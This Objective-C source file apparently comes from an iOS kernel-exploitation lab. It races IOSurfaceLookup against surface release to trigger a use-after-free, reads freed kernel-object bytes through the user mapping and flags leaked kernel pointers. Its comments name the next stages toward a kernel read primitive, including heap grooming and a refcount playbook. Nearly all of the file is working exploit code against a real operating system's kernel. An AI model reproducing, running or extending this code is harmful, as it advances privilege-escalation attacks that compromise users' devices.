//
//  P193FetchReleaseRace.m — the IOSurface fetch-vs-release race (note 296 §52).
//
//  The window (23F77 + 24C65, RE'd 2026-12-14/17): IOSurfaceLookup's wrapper
//  (0xfffffff009867f18 on 23F77) is retain-if-alive — table find, access
//  check, then retain ONLY if the count is non-zero. A surface whose last
//  reference drops between find and retain leaves the fetcher holding a
//  dead object (note 103/184; the global/insecure path lets OUR app fetch
//  by id at all — p081/p082 device-proven, 24/24).
//
//  THIS PROBE (one tap, PANIC-POSSIBLE):
//    S1 (panic-free): 3 canary surfaces created and HELD (0x4000, magic
//        0xC1930000|sid per qword). The lowest sid is the race target.
//    S2 (self-armed, ~12 s): two threads.
//        R1  fetch racer: IOSurfaceLookup(target) -> useCount -> magic
//            read -> CFRelease, tight loop, fault-guarded inspect.
//            Anomaly = useCount 0 while we hold the lookup ref (the
//            retain-if-alive returned a dying/dead object), or magic
//            mismatch (the id now resolves to foreign content).
//        R2  lifecycle churn: create 0x4000 magic surface + CFRelease,
//            tight loop — recycles ids through the freed pool.
//    S3 (verdict): anomaly counters + first-anomaly receipts. A hit is
//        occupancy-class evidence for the card, NOT hasKread (the gate
//        stays kread32(kbase)==0xfeedfacf). Panic = receipt (.ips FIRST).
//
//  SELF-ARMING: the tap is the deliberate act. Documents/p193_noarm.txt
//  reverts to the manual arm law (then p193_arm.txt is required).
//

#import "P193FetchReleaseRace.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <Foundation/Foundation.h>
#import <dlfcn.h>
#import <fcntl.h>
#import <signal.h>
#import <setjmp.h>
#import <pthread.h>
#import <stdatomic.h>
#import <stdlib.h>
#import <string.h>
#import <time.h>
#import <unistd.h>

#define P193_BUILD  @"p193-fetchrace-v3-zombieinfo"
#define P193_SECONDS 12

static sigjmp_buf p193_jmp;
static volatile int p193_in = 0;
static void p193_fault(int sig) {
    if (p193_in) { p193_in = 0; siglongjmp(p193_jmp, sig); }
    signal(sig, SIG_DFL); raise(sig);
}
static void p193_guards(void) {
    signal(SIGTRAP, p193_fault); signal(SIGSEGV, p193_fault);
    signal(SIGBUS, p193_fault);  signal(SIGILL, p193_fault);
}

typedef void *(*p193_create_t)(CFDictionaryRef);
typedef uint32_t (*p193_getid_t)(void *);
typedef void *(*p193_lookup_t)(uint32_t);
typedef uint32_t (*p193_usecount_t)(void *);
typedef void *(*p193_base_t)(void *);
typedef size_t (*p193_allocsz_t)(void *);

static p193_create_t    p193_sfCreate;
static p193_getid_t     p193_sfGetID;
static p193_lookup_t    p193_sfLookup;
static p193_usecount_t  p193_sfUseCount;
static p193_base_t      p193_sfBase;
static p193_allocsz_t   p193_sfAllocSz;

static CFDictionaryRef p193_surf_dict(void) {
    int32_t w = 64, h = 64, bpe = 4, bpr = w * 4, as = w * h * 4; /* 0x4000 */
    const int32_t vv[5] = { w, h, bpe, bpr, as };
    const void *keys[5] = { CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
        CFSTR("IOSurfaceBytesPerElement"), CFSTR("IOSurfaceBytesPerRow"),
        CFSTR("IOSurfaceAllocSize") };
    CFNumberRef n[5];
    for (int i = 0; i < 5; i++) n[i] = CFNumberCreate(NULL, kCFNumberSInt32Type, &vv[i]);
    CFDictionaryRef d = CFDictionaryCreate(NULL, keys, (const void **)n, 5,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    for (int i = 0; i < 5; i++) CFRelease(n[i]);
    return d;
}

/* per-surface magic: every qword carries the sid */
static uint64_t p193_magic(uint32_t sid) {
    return 0xC193000000000000ull | (uint64_t)sid | ((uint64_t)sid << 24);
}

struct p193_shared {
    atomic_bool stop;
    atomic_uint hot_sid;      /* v2: the sid R2 just released (the race id) */
    atomic_ulong r1_lookups, r1_lookNull, r1_alias, r1_magicMiss;
    atomic_ulong r2_creates, r2_fail;
    atomic_bool dump_valid;   /* first mismatch: 8 qwords + the zombie identity */
    uint64_t dump[8];
    uint32_t z_rt, z_uc, z_sz;
};

static void *p193_r1(void *u) {
    /* v2: fetch the sid R2 JUST released. The device law from v1: useCount
       does not count lookup references on this build (our held canary reads
       0 at creation), so the uc detector is gone; the detectors are the
       round-trip id, the magic, and — the payoff — the CONTENT of a dying
       object: freed-kernel-object bytes read through the user mapping. */
    struct p193_shared *s = (struct p193_shared *)u;
    while (!atomic_load(&s->stop)) {
        uint32_t sid = atomic_load(&s->hot_sid);
        if (!sid) continue;
        void *f = p193_sfLookup(sid);
        if (!f) { atomic_fetch_add(&s->r1_lookNull, 1); continue; }
        atomic_fetch_add(&s->r1_lookups, 1);
        volatile int sig = 0;
        if (sigsetjmp(p193_jmp, 1) == 0) {
            p193_in = 1;
            uint32_t rt = p193_sfGetID ? p193_sfGetID(f) : sid;
            void *base = p193_sfBase ? p193_sfBase(f) : NULL;
            uint64_t q0 = base ? *(volatile uint64_t *)base : 0;
            p193_in = 0;
            if (rt != sid) atomic_fetch_add(&s->r1_alias, 1);
            if (base && q0 != p193_magic(sid)) {
                unsigned long n = atomic_fetch_add(&s->r1_magicMiss, 1);
                if (n == 0) {
                    volatile uint64_t *w = (volatile uint64_t *)base;
                    for (int k = 0; k < 8; k++) s->dump[k] = w[k];
                    /* v3: identify the shape — a zombie object whose PAGES were
                       rebound (GetID still = sid, content = the next surface)
                       vs table aliasing (GetID != sid). useCount + size too. */
                    s->z_rt = rt; s->z_uc = p193_sfUseCount ? p193_sfUseCount(f) : 0;
                    s->z_sz = p193_sfAllocSz ? p193_sfAllocSz(f) : 0;
                    atomic_store(&s->dump_valid, true);
                }
            }
            (void)sig;
        } else {
            p193_in = 0; sig = 1;
        }
        CFRelease(f);
        if (sig) break;   /* a fault survived the guard: stop this racer */
    }
    return NULL;
}

static void *p193_r2(void *u) {
    struct p193_shared *s = (struct p193_shared *)u;
    CFDictionaryRef d = p193_surf_dict();
    uint64_t magic = 0xC1930000DEADBEEFull;
    while (!atomic_load(&s->stop)) {
        void *f = p193_sfCreate ? p193_sfCreate(d) : NULL;
        if (!f) { atomic_fetch_add(&s->r2_fail, 1); continue; }
        atomic_fetch_add(&s->r2_creates, 1);
        uint32_t sid = p193_sfGetID ? p193_sfGetID(f) : 0;
        void *base = p193_sfBase ? p193_sfBase(f) : NULL;
        if (base) {
            volatile uint64_t *w = (volatile uint64_t *)base;
            uint64_t m = p193_magic(sid);
            for (int k = 0; k < 8; k++) w[k] = m;
        }
        if (sid) atomic_store(&s->hot_sid, sid);   /* publish, then drop the last ref */
        CFRelease(f);
    }
    if (d) CFRelease(d);
    return NULL;
}

@implementation P193FetchReleaseRace

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *logPath = [docs stringByAppendingPathComponent:@"p193_fetchrace_log.txt"];
    int lfd = open(logPath.UTF8String, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    void (^L)(NSString *) = ^(NSString *s) {
        [log appendString:s]; [log appendString:@"\n"];
        if (lfd >= 0) { const char *c = s.UTF8String; write(lfd, c, strlen(c)); write(lfd, "\n", 1); fcntl(lfd, F_FULLFSYNC); }
    };
    void (^SYNC)(void) = ^(void) { if (lfd >= 0) fcntl(lfd, F_FULLFSYNC); };
    p193_guards();

    L([NSString stringWithFormat:@"=== p193 session %@ BUILD %@ ===",
       LabLocalMilitaryNow() ?: @"?", P193_BUILD]);
    L([NSString stringWithFormat:@"machine %@  os %@", [LabDeviceProfile machine] ?: @"?",
       [LabDeviceProfile osversion] ?: @"?"]);
    L(@"THE WINDOW: the fetch wrapper is retain-if-alive (notes 103/184; the "
      @"global/insecure path lets this app fetch by id at all). A surface freed "
      @"between the id find and the retain leaves the fetcher holding a dead "
      @"object. This probe races OUR held canary surface against lifecycle churn.");
    L(@"[!] PANIC-POSSIBLE; one tap per force-quit. Panic = receipt (.ips FIRST).");

    NSString *armPath = [docs stringByAppendingPathComponent:@"p193_noarm.txt"];
    if ([[NSFileManager defaultManager] fileExistsAtPath:armPath]) {
        NSString *armFile = [docs stringByAppendingPathComponent:@"p193_arm.txt"];
        if (![[NSFileManager defaultManager] fileExistsAtPath:armFile]) {
            L(@"[arm] kill switch present and no p193_arm.txt — MANUAL ARM LAW: "
              @"create Documents/p193_arm.txt and re-tap.");
            if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
            return log;
        }
    }
    L(@"[arm] SELF-ARMED (kill switch p193_noarm.txt absent — the tap is the deliberate act).");
    SYNC();

    p193_sfCreate   = (p193_create_t)dlsym(RTLD_DEFAULT, "IOSurfaceCreate");
    p193_sfGetID    = (p193_getid_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetID");
    p193_sfLookup   = (p193_lookup_t)dlsym(RTLD_DEFAULT, "IOSurfaceLookup");
    p193_sfUseCount = (p193_usecount_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetUseCount");
    p193_sfBase     = (p193_base_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetBaseAddress");
    p193_sfAllocSz  = (p193_allocsz_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetAllocSize");
    L([NSString stringWithFormat:@"dlsym: create=%d getid=%d lookup=%d usecount=%d base=%d allocsz=%d",
       p193_sfCreate != NULL, p193_sfGetID != NULL, p193_sfLookup != NULL,
       p193_sfUseCount != NULL, p193_sfBase != NULL, p193_sfAllocSz != NULL]);
    if (!p193_sfCreate || !p193_sfGetID || !p193_sfLookup || !p193_sfBase) {
        L(@"STOP: symbol resolution failed"); if (lfd>=0){fcntl(lfd,F_FULLFSYNC);close(lfd);} return log;
    }

    /* ---- S1: the held canaries (panic-free) ---- */
    CFDictionaryRef d = p193_surf_dict();
    uint32_t sids[3] = {0, 0, 0};
    void *held[3] = {NULL, NULL, NULL};
    int nHeld = 0;
    for (int i = 0; i < 3; i++) {
        void *f = p193_sfCreate(d);
        if (!f) { L(@"STOP: create failed"); goto s1fail; }
        uint32_t sid = p193_sfGetID(f);
        void *base = p193_sfBase(f);
        if (base) {
            volatile uint64_t *w = (volatile uint64_t *)base;
            uint64_t m = p193_magic(sid);
            for (size_t k = 0; k < 0x4000 / 8; k++) w[k] = m;
        }
        sids[nHeld] = sid; held[nHeld] = f; nHeld++;
        L([NSString stringWithFormat:@"canary[%d] sid=%u useCount=%u magic=0x%llx held",
           i, sid, p193_sfUseCount ? p193_sfUseCount(f) : 0,
           (unsigned long long)(base ? *(volatile uint64_t *)base : 0)]);
    }
    CFRelease(d); d = NULL;

    {
        L([NSString stringWithFormat:@"--- S2 (self-armed): race on RELEASED ids for %d s "
          @"(the held canaries are the control; v1's uc detector was the baseline, "
          @"useCount does not count lookup refs on this build) ---", P193_SECONDS]);

        struct p193_shared *s = calloc(1, sizeof *s);
        atomic_store(&s->stop, false);

        pthread_t t1, t2;
        pthread_create(&t1, NULL, p193_r1, s);
        pthread_create(&t2, NULL, p193_r2, s);
        struct timespec ts; clock_gettime(CLOCK_MONOTONIC, &ts);
        time_t deadline = time(NULL) + P193_SECONDS;
        while (time(NULL) < deadline) usleep(100000);
        atomic_store(&s->stop, true);
        pthread_join(t1, NULL); pthread_join(t2, NULL);

        L([NSString stringWithFormat:@"R1 fetch racer: lookups=%llu null=%llu alias=%llu magicMiss=%llu",
           (unsigned long long)atomic_load(&s->r1_lookups),
           (unsigned long long)atomic_load(&s->r1_lookNull),
           (unsigned long long)atomic_load(&s->r1_alias),
           (unsigned long long)atomic_load(&s->r1_magicMiss)]);
        L([NSString stringWithFormat:@"R2 churn: creates=%llu fail=%llu",
           (unsigned long long)atomic_load(&s->r2_creates),
           (unsigned long long)atomic_load(&s->r2_fail)]);

        /* ---- S3: the verdict ---- */
        unsigned long anoms = atomic_load(&s->r1_alias) + atomic_load(&s->r1_magicMiss);
        if (anoms > 0) {
            L(@"=== RECEIPT-CLASS DIVERGENCE ===");
            L([NSString stringWithFormat:@"  id round-trip broke: %llu (lookup handed back a different surface — id reuse/alias window)",
               (unsigned long long)atomic_load(&s->r1_alias)]);
            L([NSString stringWithFormat:@"  magic mismatch on a just-released id: %llu", 
               (unsigned long long)atomic_load(&s->r1_magicMiss)]);
            if (atomic_load(&s->dump_valid)) {
                L([NSString stringWithFormat:@"  zombie identity: looked-up sid (read at race time) vs GetID=%u "
                  @"useCount=%u allocSize=%u — GetID==sid + foreign content = the object's "
                  @"PAGES were rebound (zombie object); GetID!=sid = table aliasing",
                  s->z_rt, s->z_uc, s->z_sz]);
                L(@"  the first mismatched read, 8 qwords through the user mapping:");
                for (int k = 0; k < 8; k++)
                    L([NSString stringWithFormat:@"    +0x%02x 0x%016llx%s", k * 8,
                       (unsigned long long)s->dump[k],
                       ((s->dump[k] >> 32) >= 0xffffffe0 && (s->dump[k] >> 32) <= 0xffffffee) ||
                       (s->dump[k] >> 32) == 0xfffffe00 ? "   <-- kernel-band" : ""]);
                L(@"  freed-kernel-object bytes read through the mapping = the "
                  @"UAF read receipt; kernel-band values above are leak-class.");
            }
            L(@"  occupancy/leak-class evidence for the card. NOT hasKread (kread32 gate). "
              @"Next: the reclaim groom + kread via the refcount playbook.");
        } else {
            L(@"no divergence this boot — the window did not open under this "
              @"race shape. Honest negative; re-tap re-rolls it. Next levers: "
              @"tighten the release-to-fetch gap (same-CPU pinning), or race "
              @"a foreign sid (p082 lane).");
        }
        free(s);
    }

s1fail:
    if (d) CFRelease(d);
    for (int i = 0; i < nHeld; i++) if (held[i]) CFRelease(held[i]);
    L(@"hasKread=NO. Panic = receipt (pull the .ips before re-tap).");
    SYNC();
    if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
    return log;
}

@end
